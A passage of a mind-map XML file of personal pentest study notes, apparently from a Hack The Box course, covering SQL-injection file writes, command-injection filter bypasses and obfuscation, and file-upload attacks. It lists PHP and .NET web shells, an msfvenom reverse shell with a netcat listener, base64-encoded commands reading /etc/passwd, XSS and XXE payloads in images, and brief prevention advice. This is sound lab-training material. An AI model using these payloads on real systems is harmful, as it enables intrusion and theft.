</node>
<node TEXT="Writing Local Files" ID="ID_765829345" CREATED="1796705347826" MODIFIED="1796705349030">
<node TEXT="--file-write / --file-dest" ID="ID_923214083" CREATED="1796705359456" MODIFIED="1796705365777"/>
<node TEXT="echo &apos;&lt;?php system($_GET[&quot;cmd&quot;]); ?&gt;&apos; &gt; shell.php" ID="ID_1522369296" CREATED="1796705378663" MODIFIED="1796705379394"/>
<node TEXT="sqlmap -u &quot;http://www.example.com/?id=1&quot; --file-write &quot;shell.php&quot; --file-dest &quot;/var/www/html/shell.php&quot;" ID="ID_1665369353" CREATED="1796705394591" MODIFIED="1796705395254"/>
<node TEXT="curl http://www.example.com/shell.php?cmd=ls+-la" ID="ID_1011057475" CREATED="1796705409583" MODIFIED="1796705410238"/>
</node>
<node TEXT="OS Command Execution" ID="ID_600058156" CREATED="1796705424313" MODIFIED="1796705425907">
<node TEXT="--os-shell" ID="ID_1893656969" CREATED="1796706404882" MODIFIED="1796706406090"/>
<node TEXT="sqlmap -u &quot;http://www.example.com/?id=1&quot; --os-shell" ID="ID_1120536848" CREATED="1796706462368" MODIFIED="1796706463321">
<node TEXT="(defaults to UNION technique)" ID="ID_384039888" CREATED="1796707346463" MODIFIED="1796707369063"/>
</node>
<node TEXT="sqlmap -u &quot;http://www.example.com/?id=1&quot; --os-shell --technique=E" ID="ID_986050155" CREATED="1796707370972" MODIFIED="1796707372017"/>
</node>
</node>
</node>
<node TEXT="Command Injections" FOLDED="true" POSITION="bottom_or_right" ID="ID_559380558" CREATED="1796709925470" MODIFIED="1796709926986">
<edge COLOR="#00007c"/>
<node TEXT="Detection" ID="ID_396339064" CREATED="1796712601299" MODIFIED="1796712602769">
<node TEXT="" ID="ID_613014888" CREATED="1796714060421" MODIFIED="1796714070454">
<hook URI="Screenshot%202026-12-08%20141009.png" SIZE="0.53715307" NAME="ExternalObject"/>
</node>
<node TEXT="write our expected input (e.g., an IP), then use any of the above operators, and then write our new command" ID="ID_776181729" CREATED="1796714072429" MODIFIED="1796714073076"/>
<node TEXT="Note: ; will not work if the command was being executed with Windows Command Line (CMD), but would still work if it was being executed with Windows PowerShell." ID="ID_888356017" CREATED="1796714670883" MODIFIED="1796714689012"/>
<node TEXT="Other Injection Operators" ID="ID_1146731912" CREATED="1796721374232" MODIFIED="1796721375663">
<node TEXT="&amp;&amp; operator" ID="ID_878802033" CREATED="1796721393201" MODIFIED="1796721397875"/>
<node TEXT="|| operator" ID="ID_1781684961" CREATED="1796784544952" MODIFIED="1796784549024"/>
<node TEXT="" ID="ID_916489217" CREATED="1796790152235" MODIFIED="1796793688408">
<hook URI="Screenshot%202026-12-09%20112309.png" SIZE="0.6036217" NAME="ExternalObject"/>
</node>
</node>
</node>
<node TEXT="Identifying Filters" ID="ID_1367351789" CREATED="1796793699659" MODIFIED="1796793701399">
<node TEXT="Filter/WAF Detection" ID="ID_1782682901" CREATED="1796793731167" MODIFIED="1796793732668">
<node TEXT="If the error message displayed a different page, with information like our IP and our request, this may indicate that it was denied by a WAF" ID="ID_919931701" CREATED="1796795003320" MODIFIED="1796795004470"/>
</node>
<node TEXT="Bypass Blacklisted Spaces" ID="ID_800258898" CREATED="1796799012944" MODIFIED="1796799013605">
<node TEXT="Using Tabs (%09) or new-line character (%0a)" ID="ID_1592641810" CREATED="1796799067808" MODIFIED="1796801094314"/>
<node TEXT="Using $IFS" ID="ID_191339120" CREATED="1796799091578" MODIFIED="1796801736384">
<node TEXT="its default value is a space and a tab" ID="ID_693913789" CREATED="1796799315984" MODIFIED="1796799317344"/>
<node TEXT="127.0.0.1%0a${IFS}" ID="ID_948570757" CREATED="1796799324656" MODIFIED="1796799325193"/>
</node>
<node TEXT="Using Brace Expansion" ID="ID_614852327" CREATED="1796799367626" MODIFIED="1796799370690">
<node TEXT="127.0.0.1%0a{ls,-la}" ID="ID_390696460" CREATED="1796799831996" MODIFIED="1796799833588"/>
</node>
<node TEXT="https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection#bypass-without-space" ID="ID_81588656" CREATED="1796799920148" MODIFIED="1796799921890"/>
</node>
<node TEXT="Bypassing Other Blacklisted Characters" ID="ID_852030910" CREATED="1796804575236" MODIFIED="1796804575826">
<node TEXT="Using Environment Variables" ID="ID_423686057" CREATED="1796801224327" MODIFIED="1796804587745">
<node TEXT="Linux" ID="ID_1965906443" CREATED="1796801749709" MODIFIED="1796803794343">
<node TEXT="echo ${PATH}" ID="ID_1233298241" CREATED="1796801779941" MODIFIED="1796801781091">
<node TEXT="echo ${PATH:0:1}" ID="ID_1436634662" CREATED="1796801798040" MODIFIED="1796801799269"/>
</node>
<node TEXT="echo ${LS_COLORS:10:1}" ID="ID_682502074" CREATED="1796802823852" MODIFIED="1796802825649">
<node TEXT="=&gt; ;" ID="ID_714087331" CREATED="1796802864090" MODIFIED="1796802869675"/>
</node>
<node TEXT="printenv to print all environment variables" ID="ID_938631752" CREATED="1796804479573" MODIFIED="1796804495168"/>
<node TEXT="ip=127.0.0.1%0a{${PWD:12:1}${PATH:2:1},${PATH:0:1}home}" ID="ID_1683115500" CREATED="1796807774276" MODIFIED="1796807819599"/>
</node>
<node TEXT="Windows" ID="ID_450765246" CREATED="1796803778859" MODIFIED="1796803779914">
<node TEXT="echo %HOMEPATH:~6,-11%" ID="ID_1641087497" CREATED="1796804320923" MODIFIED="1796804322609">
<node TEXT="%HOMEPATH% -&gt; \Users\htb-student" ID="ID_96563459" CREATED="1796804252430" MODIFIED="1796804254395"/>
<node TEXT="~6 -&gt; \htb-student" ID="ID_636045552" CREATED="1796804263298" MODIFIED="1796804264919"/>
<node TEXT="-11 -&gt; \" ID="ID_1930414362" CREATED="1796804288649" MODIFIED="1796804290174"/>
</node>
<node TEXT="Windows PowerShell" ID="ID_518433693" CREATED="1796804382331" MODIFIED="1796804382849">
<node TEXT="$env:HOMEPATH[0]" ID="ID_739471643" CREATED="1796804407566" MODIFIED="1796804408784"/>
<node TEXT="Get-ChildItem Env: to print all environment variables" ID="ID_1283573920" CREATED="1796804443270" MODIFIED="1796804458888"/>
</node>
</node>
</node>
<node TEXT="Character Shifting" ID="ID_1216409073" CREATED="1796804527568" MODIFIED="1796804530113">
<node TEXT="starkiller9000000@htb[/htb]$ man ascii     # \ is on 92, before it is [ on 91&#xa;starkiller9000000@htb[/htb]$ echo $(tr &apos;!-}&apos; &apos;&quot;-~&apos;&lt;&lt;&lt;[)&#xa;&#xa;\" ID="ID_1024964246" CREATED="1796804665260" MODIFIED="1796804691442"/>
</node>
</node>
<node TEXT="Bypassing Blacklisted Commands" ID="ID_1937307666" CREATED="1796807913697" MODIFIED="1796807915310">
<node TEXT="Linux &amp; Windows" ID="ID_657473313" CREATED="1796867547668" MODIFIED="1796867549778">
<node TEXT="w&apos;h&apos;o&apos;am&apos;i" ID="ID_1681923340" CREATED="1796868293850" MODIFIED="1796868295148"/>
<node TEXT="w&quot;h&quot;o&quot;am&quot;i" ID="ID_59220186" CREATED="1796868315563" MODIFIED="1796868317042"/>
<node TEXT="we cannot mix types of quotes and the number of quotes must be even" ID="ID_631618788" CREATED="1796868325620" MODIFIED="1796868326247"/>
</node>
<node TEXT="Linux Only" ID="ID_1282274372" CREATED="1796868337544" MODIFIED="1796868339323">
<node TEXT="who$@ami" ID="ID_885409263" CREATED="1796868674029" MODIFIED="1796869823697"/>
<node TEXT="w\ho\am\i" ID="ID_1090072462" CREATED="1796868693417" MODIFIED="1796869833219"/>
<node TEXT="the number of characters do not have to be even" ID="ID_209470529" CREATED="1796868734833" MODIFIED="1796868735967"/>
<node TEXT="Eg: ip=127.0.0.1%0a{ca$@t,${PATH:0:1}home${PATH:0:1}1nj3c70r${PATH:0:1}flag.txt}" ID="ID_1370958" CREATED="1796869757874" MODIFIED="1796869760861"/>
</node>
<node TEXT="Windows Only" ID="ID_1552616342" CREATED="1796868814351" MODIFIED="1796868815475">
<node TEXT="who^ami" ID="ID_1283312382" CREATED="1796868832551" MODIFIED="1796868833887"/>
</node>
</node>
<node TEXT="Advanced Command Obfuscation" ID="ID_1034348958" CREATED="1796869812696" MODIFIED="1796869814406">
<node TEXT="Case Manipulation" ID="ID_1284739774" CREATED="1796869870600" MODIFIED="1796869871917">
<node TEXT="Linux systems are case-sensitive" ID="ID_1135884318" CREATED="1796869924240" MODIFIED="1796869925172">
<node TEXT="$(tr &quot;[A-Z]&quot; &quot;[a-z]&quot;&lt;&lt;&lt;&quot;WhOaMi&quot;)" ID="ID_1097721887" CREATED="1796870023971" MODIFIED="1796870025127"/>
<node TEXT="$(a=&quot;WhOaMi&quot;;printf %s &quot;${a,,}&quot;)" ID="ID_1647299467" CREATED="1796870321547" MODIFIED="1796870322471"/>
<node TEXT="always be sure not to use any filtered characters" ID="ID_1130672861" CREATED="1796870203879" MODIFIED="1796870205724">
<node TEXT="$(tr%09&quot;[A-Z]&quot;%09&quot;[a-z]&quot;&lt;&lt;&lt;&quot;WhOaMi&quot;)" ID="ID_1071610518" CREATED="1796870217044" MODIFIED="1796870250552"/>
</node>
</node>
<node TEXT="PowerShell and CMD are case-insensitive" ID="ID_1573144737" CREATED="1796869935013" MODIFIED="1796869935613">
<node TEXT="WhOaMi" ID="ID_1526085078" CREATED="1796869954106" MODIFIED="1796869955300"/>
</node>
</node>
<node TEXT="Reversed Commands" ID="ID_304420006" CREATED="1796870345392" MODIFIED="1796870346089">
<node TEXT="Linux" ID="ID_1851293020" CREATED="1796870514524" MODIFIED="1796870517624">
<node TEXT="echo &apos;whoami&apos; | rev" ID="ID_32840075" CREATED="1796870518248" MODIFIED="1796870648680">
<node TEXT="$(rev&lt;&lt;&lt;&apos;imaohw&apos;)" ID="ID_1523430863" CREATED="1796870649582" MODIFIED="1796870651101"/>
</node>
</node>
<node TEXT="Windows" ID="ID_791577571" CREATED="1796870556802" MODIFIED="1796870559038">
<node TEXT="&quot;whoami&quot;[-1..-20] -join &apos;&apos;" ID="ID_561331466" CREATED="1796870559431" MODIFIED="1796870560387">
<node TEXT="iex &quot;$(&apos;imaohw&apos;[-1..-20] -join &apos;&apos;)&quot;" ID="ID_523066756" CREATED="1796870640569" MODIFIED="1796870642106"/>
</node>
</node>
</node>
<node TEXT="Encoded Commands" ID="ID_882858258" CREATED="1796870686193" MODIFIED="1796870686903">
<node TEXT="base64 encoding" ID="ID_998593876" CREATED="1796871150074" MODIFIED="1796873251346">
<node TEXT="Linux" ID="ID_1416591358" CREATED="1796871210536" MODIFIED="1796871288026">
<node TEXT="Note: using &lt;&lt;&lt; to avoid using a pipe |, which is a filtered character" ID="ID_919318286" CREATED="1796871211993" MODIFIED="1796871214474"/>
<node TEXT="echo -n &apos;cat /etc/passwd | grep 33&apos; | base64" ID="ID_1348524966" CREATED="1796871153978" MODIFIED="1796871154926">
<node TEXT="bash&lt;&lt;&lt;$(base64 -d&lt;&lt;&lt;Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)" ID="ID_1964762423" CREATED="1796871162163" MODIFIED="1796871163586"/>
<node TEXT="By pass space filtering: bash&lt;&lt;&lt;$(base64%09-d&lt;&lt;&lt;Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)" ID="ID_809742918" CREATED="1796874112619" MODIFIED="1796874138480"/>
</node>
<node TEXT="echo -n whoami | iconv -f utf-8 -t utf-16le | base64" ID="ID_131160554" CREATED="1796873640290" MODIFIED="1796873640975"/>
</node>
<node TEXT="Windows" ID="ID_1930774657" CREATED="1796871268208" MODIFIED="1796871273930">
<node TEXT="[Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes(&apos;whoami&apos;))" ID="ID_45871340" CREATED="1796871274451" MODIFIED="1796871275528">
<node TEXT="iex &quot;$([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String(&apos;dwBoAG8AYQBtAGkA&apos;)))&quot;" ID="ID_1766948200" CREATED="1796873463186" MODIFIED="1796873464951"/>
</node>
</node>
</node>
<node TEXT="https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection#bypass-with-variable-expansion" ID="ID_908538129" CREATED="1796873785403" MODIFIED="1796873786815"/>
</node>
</node>
<node TEXT="Evasion Tools" ID="ID_389909407" CREATED="1796874160400" MODIFIED="1796874160931">
<node TEXT="Linux (Bashfuscator)" ID="ID_1183830434" CREATED="1796874186341" MODIFIED="1796874187518">
<node TEXT="Install" ID="ID_1658042517" CREATED="1796874188123" MODIFIED="1796874192428">
<node TEXT="starkiller9000000@htb[/htb]$ git clone https://github.com/Bashfuscator/Bashfuscator&#xa;starkiller9000000@htb[/htb]$ cd Bashfuscator&#xa;starkiller9000000@htb[/htb]$ pip3 install setuptools==65&#xa;starkiller9000000@htb[/htb]$ python3 setup.py install --user" ID="ID_1429503440" CREATED="1796874202669" MODIFIED="1796874203929"/>
</node>
<node TEXT="starkiller9000000@htb[/htb]$ cd ./bashfuscator/bin/&#xa;starkiller9000000@htb[/htb]$ ./bashfuscator -h" ID="ID_290437121" CREATED="1796874238623" MODIFIED="1796874241088"/>
<node TEXT="starkiller9000000@htb[/htb]$ ./bashfuscator -c &apos;cat /etc/passwd&apos;" ID="ID_1685023249" CREATED="1796874271308" MODIFIED="1796874273045"/>
<node TEXT="starkiller9000000@htb[/htb]$ ./bashfuscator -c &apos;cat /etc/passwd&apos; -s 1 -t 1 --no-mangling --layers 1" ID="ID_152208136" CREATED="1796874323142" MODIFIED="1796874324309"/>
<node TEXT="Test to see if output command works: bash -c &apos;command&apos;" ID="ID_746463428" CREATED="1796874360402" MODIFIED="1796874393356"/>
</node>
<node TEXT="Windows (DOSfuscation)" ID="ID_747683691" CREATED="1796874682365" MODIFIED="1796874683904">
<node TEXT="Invoke-DOSfuscation&gt; SET COMMAND type C:\Users\htb-student\Desktop\flag.txt&#xa;Invoke-DOSfuscation&gt; encoding&#xa;Invoke-DOSfuscation\Encoding&gt; 1" ID="ID_764202218" CREATED="1796874786391" MODIFIED="1796874786976"/>
<node TEXT="Install" ID="ID_346971998" CREATED="1796874794934" MODIFIED="1796874797620">
<node TEXT="PS C:\htb&gt; git clone https://github.com/danielbohannon/Invoke-DOSfuscation.git&#xa;PS C:\htb&gt; cd Invoke-DOSfuscation&#xa;PS C:\htb&gt; Import-Module .\Invoke-DOSfuscation.psd1&#xa;PS C:\htb&gt; Invoke-DOSfuscation&#xa;Invoke-DOSfuscation&gt; help" ID="ID_599055652" CREATED="1796874798602" MODIFIED="1796874799327"/>
</node>
<node TEXT="can run on PowerShell for Linux: https://learn.microsoft.com/en-us/powershell/scripting/install/linux-overview?view=powershell-7.6" ID="ID_1383980358" CREATED="1796874875337" MODIFIED="1796874894660"/>
</node>
</node>
<node TEXT="Prevention" ID="ID_712069938" CREATED="1796874971316" MODIFIED="1796874972998">
<node TEXT="Input Validation" ID="ID_1173973771" CREATED="1796875170324" MODIFIED="1796875171489">
<node TEXT="input validation should be done both on the front-end and on the back-end" ID="ID_1061646321" CREATED="1796875197132" MODIFIED="1796875198138"/>
<node TEXT="filter_var in PHP" ID="ID_71134562" CREATED="1796875224564" MODIFIED="1796875228520">
<node TEXT="if (filter_var($_GET[&apos;ip&apos;], FILTER_VALIDATE_IP)) {&#xa;    // call function&#xa;} else {&#xa;    // deny request&#xa;}" ID="ID_1693630917" CREATED="1796875237570" MODIFIED="1796875239114"/>
</node>
</node>
<node TEXT="Input Sanitization" ID="ID_1212333290" CREATED="1796875479875" MODIFIED="1796875480850">
<node TEXT="PHP" ID="ID_1518842946" CREATED="1796876087095" MODIFIED="1796876088775">
<node TEXT="preg_replace" ID="ID_1987415830" CREATED="1796876088897" MODIFIED="1796876119103"/>
<node TEXT="$ip = preg_replace(&apos;/[^A-Za-z0-9.]/&apos;, &apos;&apos;, $_GET[&apos;ip&apos;]);" ID="ID_1639420511" CREATED="1796876151075" MODIFIED="1796876151572"/>
<node TEXT="if must allow all special characters, use filter_var with escapeshellcmd filter to escape any special characters" ID="ID_1151369942" CREATED="1796876460394" MODIFIED="1796876533808">
<node TEXT="Note: escaping special characters is usually not considered a secure practice" ID="ID_1967092204" CREATED="1796876479994" MODIFIED="1796876547116"/>
</node>
</node>
<node TEXT="JS" ID="ID_478350525" CREATED="1796876138568" MODIFIED="1796876139742">
<node TEXT="replace" ID="ID_1048728645" CREATED="1796876140409" MODIFIED="1796876142192"/>
<node TEXT="var ip = ip.replace(/[^A-Za-z0-9.]/g, &apos;&apos;);" ID="ID_1418170059" CREATED="1796876163416" MODIFIED="1796876165205"/>
</node>
<node TEXT="NodeJS" ID="ID_1241447188" CREATED="1796876200520" MODIFIED="1796876202566">
<node TEXT="import DOMPurify from &apos;dompurify&apos;;&#xa;var ip = DOMPurify.sanitize(ip);" ID="ID_1268481262" CREATED="1796876202690" MODIFIED="1796876203514"/>
<node TEXT="DOMPurify" ID="ID_371335710" CREATED="1796876209038" MODIFIED="1796876214089"/>
</node>
</node>
<node TEXT="Server Configuration" ID="ID_521558468" CREATED="1796876564972" MODIFIED="1796876565471">
<node TEXT="Use the web server&apos;s built-in Web Application Firewall in addition to an external WAF (e.g. Cloudflare, Fortinet, Imperva..)" ID="ID_392458303" CREATED="1796876577304" MODIFIED="1796876589399"/>
<node TEXT="Principle of Least Privilege (PoLP)" ID="ID_939273921" CREATED="1796876601536" MODIFIED="1796876602361"/>
<node TEXT="Prevent certain functions from being executed by the web server" ID="ID_627567224" CREATED="1796876614053" MODIFIED="1796876614571"/>
<node TEXT="Limit the scope accessible by the web application to its folder" ID="ID_1680889173" CREATED="1796876623642" MODIFIED="1796876624268"/>
<node TEXT="Reject double-encoded requests and non-ASCII characters in URLs" ID="ID_1140260708" CREATED="1796876652934" MODIFIED="1796876653548"/>
<node TEXT="Avoid the use of sensitive/outdated libraries and modules (e.g. PHP CGI)" ID="ID_1103727044" CREATED="1796876680097" MODIFIED="1796876680951"/>
</node>
</node>
</node>
</node>
<node TEXT="File Upload Attacks" FOLDED="true" POSITION="bottom_or_right" ID="ID_1704442525" CREATED="1796886562425" MODIFIED="1796886563153">
<edge COLOR="#007c00"/>
<node TEXT="Upload Exploitation" ID="ID_170139312" CREATED="1796889413002" MODIFIED="1796889419176">
<node TEXT="PHP" ID="ID_1435338683" CREATED="1796889490513" MODIFIED="1796889493126">
<node TEXT="https://github.com/Arrexel/phpbash" ID="ID_721342458" CREATED="1796889493316" MODIFIED="1796889494625"/>
<node TEXT="&lt;?php system($_REQUEST[&apos;cmd&apos;]); ?&gt;" ID="ID_885468647" CREATED="1796889940764" MODIFIED="1796889954405"/>
</node>
<node TEXT="https://github.com/danielmiessler/SecLists/tree/master/Web-Shells" ID="ID_1307801809" CREATED="1796889519348" MODIFIED="1796889520223"/>
<node TEXT="Note: for custom webshell, use source-view by clicking [CTRL+U]" ID="ID_1173810018" CREATED="1796890138506" MODIFIED="1796890160996"/>
<node TEXT=".NET" ID="ID_1209019408" CREATED="1796890194642" MODIFIED="1796890207547">
<node TEXT="&lt;% eval request(&apos;cmd&apos;) %&gt;" ID="ID_72567974" CREATED="1796890207744" MODIFIED="1796890208468"/>
</node>
</node>
<node TEXT="Reverse Shell" ID="ID_1730687040" CREATED="1796890243061" MODIFIED="1796890243970">
<node TEXT="PHP" ID="ID_1818176734" CREATED="1796890283154" MODIFIED="1796890285298">
<node TEXT="https://github.com/pentestmonkey/php-reverse-shell" ID="ID_1786999424" CREATED="1796890286125" MODIFIED="1796890286921"/>
</node>
<node TEXT="https://github.com/danielmiessler/SecLists/tree/master/Web-Shells" ID="ID_853942522" CREATED="1796890312172" MODIFIED="1796890312962"/>
<node TEXT="Generating Custom Reverse Shell Scripts" ID="ID_1915009870" CREATED="1796890807102" MODIFIED="1796890808191">
<node TEXT="msfvenom -p php/reverse_php LHOST=OUR_IP LPORT=OUR_PORT -f raw &gt; reverse.php" ID="ID_1219466582" CREATED="1796890899135" MODIFIED="1796890901355"/>
<node TEXT="nc -lvnp OUR_PORT" ID="ID_821078610" CREATED="1796890907403" MODIFIED="1796890908205"/>
</node>
</node>
<node TEXT="Client-Side Validation" ID="ID_1082817969" CREATED="1796893190929" MODIFIED="1796893192589">
<node TEXT="Back-end Request Modification" ID="ID_575617280" CREATED="1796894624386" MODIFIED="1796894626058">
<node TEXT="" ID="ID_363306773" CREATED="1796894641109" MODIFIED="1796894646983">
<hook URI="file_uploads_modified_upload_request.jpg" SIZE="0.2138275" NAME="ExternalObject"/>
</node>
</node>
<node TEXT="Disabling Front-end Validation" ID="ID_1733235028" CREATED="1796894671441" MODIFIED="1796894688001">
<node TEXT="Xóa hàm validation trong html đi là xong" ID="ID_1706692705" CREATED="1796894990069" MODIFIED="1796895003486"/>
</node>
</node>
<node TEXT="Blacklist Filters Bypass" ID="ID_382399298" CREATED="1796953974617" MODIFIED="1796955220854">
<node TEXT="Fuzzing Extensions" ID="ID_1293455546" CREATED="1796955212192" MODIFIED="1796955214138">
<node TEXT="https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Upload%20Insecure%20Files/Extension%20PHP/extensions.lst" ID="ID_847572811" CREATED="1796955230308" MODIFIED="1796955233118"/>
<node TEXT="https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Upload%20Insecure%20Files/Extension%20ASP" ID="ID_1814913230" CREATED="1796955235055" MODIFIED="1796955243163"/>
<node TEXT="https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-extensions.txt" ID="ID_1404110805" CREATED="1796955275329" MODIFIED="1796955276073"/>
<node TEXT="" ID="ID_1157012013" CREATED="1796956298014" MODIFIED="1796956304142">
<hook URI="file_uploads_php5_web_shell.jpg" SIZE="0.21299255" NAME="ExternalObject"/>
</node>
<node TEXT="LƯU Ý: NẾU DÙNG CAIDO THÌ PHẢI CHUYỂN SANG RAW TRƯỚC KHI GỬI SANG AUTOMATE" ID="ID_1777743944" CREATED="1796964935013" MODIFIED="1796964971414">
<font BOLD="true"/>
</node>
</node>
</node>
<node TEXT="Whitelist Filters" ID="ID_1235479419" CREATED="1796969449923" MODIFIED="1796969450901">
<node TEXT="Double Extensions" ID="ID_471525245" CREATED="1796969607030" MODIFIED="1796969608522">
<node TEXT="" ID="ID_348511385" CREATED="1796970345772" MODIFIED="1796970355458">
<hook URI="file_uploads_double_ext_request.jpg" SIZE="0.28301886" NAME="ExternalObject"/>
</node>
</node>
<node TEXT="Reverse Double Extension" ID="ID_729340618" CREATED="1796970382722" MODIFIED="1796970383754">
<node TEXT="the file upload functionality itself may not be vulnerable, but the web server configuration may lead to a vulnerability" ID="ID_1332896681" CREATED="1796970548006" MODIFIED="1796970549470">
<node TEXT=". For example, the file name (shell.php.jpg) should pass the image whitelist test as it ends with (.jpg), and it would be able to execute PHP code due to the server misconfiguration below, as it contains (.php) in its name" ID="ID_1978890283" CREATED="1796970968661" MODIFIED="1796971020157"/>
<node TEXT="&lt;FilesMatch &quot;.+\.ph(ar|p|tml)&quot;&gt;&#xa;    SetHandler application/x-httpd-php&#xa;&lt;/FilesMatch&gt;" ID="ID_1091888244" CREATED="1796971003445" MODIFIED="1796971004140"/>
</node>
<node TEXT="" ID="ID_1873319123" CREATED="1796971078250" MODIFIED="1796971130407">
<hook URI="file_uploads_reverse_double_ext_request.jpg" SIZE="0.28462997" NAME="ExternalObject"/>
</node>
</node>
<node TEXT="Character Injection" ID="ID_136313915" CREATED="1796971357580" MODIFIED="1796971358183">
<node TEXT="%20&#xa;%0a&#xa;%00&#xa;%0d0a&#xa;/&#xa;.\&#xa;.&#xa;…&#xa;:" ID="ID_152346386" CREATED="1796971397595" MODIFIED="1796971398929">
<node TEXT="Eg: shell.php%00.jpg (PHP server), shell.aspx:.jpg (Windows server)" ID="ID_1644384609" CREATED="1796972267325" MODIFIED="1796972473671"/>
<node TEXT="for char in &apos;%20&apos; &apos;%0a&apos; &apos;%00&apos; &apos;%0d0a&apos; &apos;/&apos; &apos;.\\&apos; &apos;.&apos; &apos;…&apos; &apos;:&apos;; do&#xa;    for ext in &apos;.php&apos; &apos;.phps&apos;; do&#xa;        echo &quot;shell$char$ext.jpg&quot; &gt;&gt; wordlist.txt&#xa;        echo &quot;shell$ext$char.jpg&quot; &gt;&gt; wordlist.txt&#xa;        echo &quot;shell.jpg$char$ext&quot; &gt;&gt; wordlist.txt&#xa;        echo &quot;shell.jpg$ext$char&quot; &gt;&gt; wordlist.txt&#xa;    done&#xa;done" ID="ID_118009264" CREATED="1796972536243" MODIFIED="1796972536997"/>
</node>
</node>
</node>
<node TEXT="Type Filters" ID="ID_130046562" CREATED="1796975091551" MODIFIED="1796975096283">
<node TEXT="Content-Type Header" ID="ID_64905910" CREATED="1796975104797" MODIFIED="1796975108999">
<node TEXT="https://github.com/danielmiessler/SecLists/blob/master/Discovery/Web-Content/web-all-content-types.txt" ID="ID_1475986102" CREATED="1796976759405" MODIFIED="1796976772393"/>
<node TEXT="starkiller9000000@htb[/htb]$ wget https://raw.githubusercontent.com/danielmiessler/SecLists/refs/heads/master/Discovery/Web-Content/web-all-content-types.txt&#xa;starkiller9000000@htb[/htb]$ cat web-all-content-types.txt | grep &apos;image/&apos; &gt; image-content-types.txt" ID="ID_1996577225" CREATED="1796976867560" MODIFIED="1796976868095"/>
</node>
<node TEXT="File Content" ID="ID_617325824" CREATED="1796975109690" MODIFIED="1796975114075">
<node TEXT="MIME-Type" ID="ID_1089136763" CREATED="1796982260140" MODIFIED="1796982264164">
<node TEXT="starkiller9000000@htb[/htb]$ echo &quot;GIF8&quot; &gt; text.jpg&#xa;starkiller9000000@htb[/htb]$ file text.jpg&#xa;text.jpg: GIF image data" ID="ID_1943019141" CREATED="1797064250022" MODIFIED="1797064251362"/>
<node TEXT="" ID="ID_1528836154" CREATED="1797066534303" MODIFIED="1797066544726">
<hook URI="file_uploads_bypass_mime_type_request.jpg" SIZE="0.28901735" NAME="ExternalObject"/>
</node>
<node TEXT="" ID="ID_442466509" CREATED="1797068833597" MODIFIED="1797068841686">
<hook URI="Screenshot%202026-12-12%20164639.png" SIZE="1.0" NAME="ExternalObject"/>
</node>
</node>
</node>
</node>
<node TEXT="Limited File Uploads" ID="ID_66960707" CREATED="1797142406506" MODIFIED="1797142407062">
<node TEXT="XSS" ID="ID_1115311411" CREATED="1797144441112" MODIFIED="1797144442369">
<node TEXT="include an XSS payload in one of the Metadata parameters that accept raw text, like the Comment or Artist parameters" ID="ID_416371120" CREATED="1797149381311" MODIFIED="1797149382632">
<node TEXT="exiftool -Comment=&apos; &quot;&gt;&lt;img src=1 onerror=alert(window.origin)&gt;&apos; HTB.jpg" ID="ID_922677582" CREATED="1797149389486" MODIFIED="1797149390775"/>
<node TEXT="when the image&apos;s metadata is displayed or if we change the MIME-Type of the file to html/text and the web application shows it as an HTML document, the XSS payload should be triggered, and the JavaScript code will be executed" ID="ID_366691054" CREATED="1797149522765" MODIFIED="1797150773984"/>
</node>
<node TEXT="SVG images" ID="ID_248463097" CREATED="1797150694548" MODIFIED="1797150695247">
<node TEXT="&lt;?xml version=&quot;1.0&quot; encoding=&quot;UTF-8&quot;?&gt;&#xa;&lt;!DOCTYPE svg PUBLIC &quot;-//W3C//DTD SVG 1.1//EN&quot; &quot;http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd&quot;&gt;&#xa;&lt;svg xmlns=&quot;http://www.w3.org/2000/svg&quot; version=&quot;1.1&quot; width=&quot;1&quot; height=&quot;1&quot;&gt;&#xa;    &lt;rect x=&quot;1&quot; y=&quot;1&quot; width=&quot;1&quot; height=&quot;1&quot; fill=&quot;green&quot; stroke=&quot;black&quot; /&gt;&#xa;    &lt;script type=&quot;text/javascript&quot;&gt;alert(window.origin);&lt;/script&gt;&#xa;&lt;/svg&gt;" ID="ID_1468928321" CREATED="1797150833933" MODIFIED="1797150835535"/>
<node TEXT="the XSS payload will be triggered whenever the image is displayed" ID="ID_1875160507" CREATED="1797150848260" MODIFIED="1797150849359"/>
</node>
</node>
<node TEXT="XXE" ID="ID_1677889447" CREATED="1797151143221" MODIFIED="1797151144503">
<node TEXT="SVG images" ID="ID_601048998" CREATED="1797151160060" MODIFIED="1797151161430">
<node TEXT="&lt;?xml version=&quot;1.0&quot; encoding=&quot;UTF-8&quot;?&gt;&#xa;&lt;!DOCTYPE svg [ &lt;!ENTITY xxe SYSTEM &quot;file:///etc/passwd&quot;&gt; ]&gt;&#xa;&lt;svg&gt;&amp;xxe;&lt;/svg&gt;" ID="ID_119008158" CREATED="1797151177189" MODIFIED="1797151178366">
<node TEXT="" ID="ID_1160487986" CREATED="1797224599809" MODIFIED="1797224608032">
<hook URI="Screenshot%202026-12-14%20120305.png" SIZE="0.9009009" NAME="ExternalObject"/>
</node>
</node>
<node TEXT="&lt;?xml version=&quot;1.0&quot; encoding=&quot;UTF-8&quot;?&gt;&#xa;&lt;!DOCTYPE svg [ &lt;!ENTITY xxe SYSTEM &quot;php://filter/convert.base64-encode/resource=index.php&quot;&gt; ]&gt;&#xa;&lt;svg&gt;&amp;xxe;&lt;/svg&gt;" ID="ID_1101020657" CREATED="1797152522660" MODIFIED="1797152524206"/>
</node>
<node TEXT="PDF, Word Documents, PowerPoint Documents" ID="ID_1406546962" CREATED="1797223388674" MODIFIED="1797223389956"/>
</node>
<node TEXT="Denial of Service (DOS)" ID="ID_338992124" CREATED="1797223547323" MODIFIED="1797223548261">
<node TEXT="XXE payloads" ID="ID_541107711" CREATED="1797223583023" MODIFIED="1797223584425"/>
<node TEXT="Decompression Bomb" ID="ID_709148462" CREATED="1797223767494" MODIFIED="1797223767943">
<node TEXT="upload a malicious archive containing nested ZIP archives within it, which can eventually lead to many Petabytes of data" ID="ID_1840912044" CREATED="1797223808176" MODIFIED="1797223809728"/>
</node>
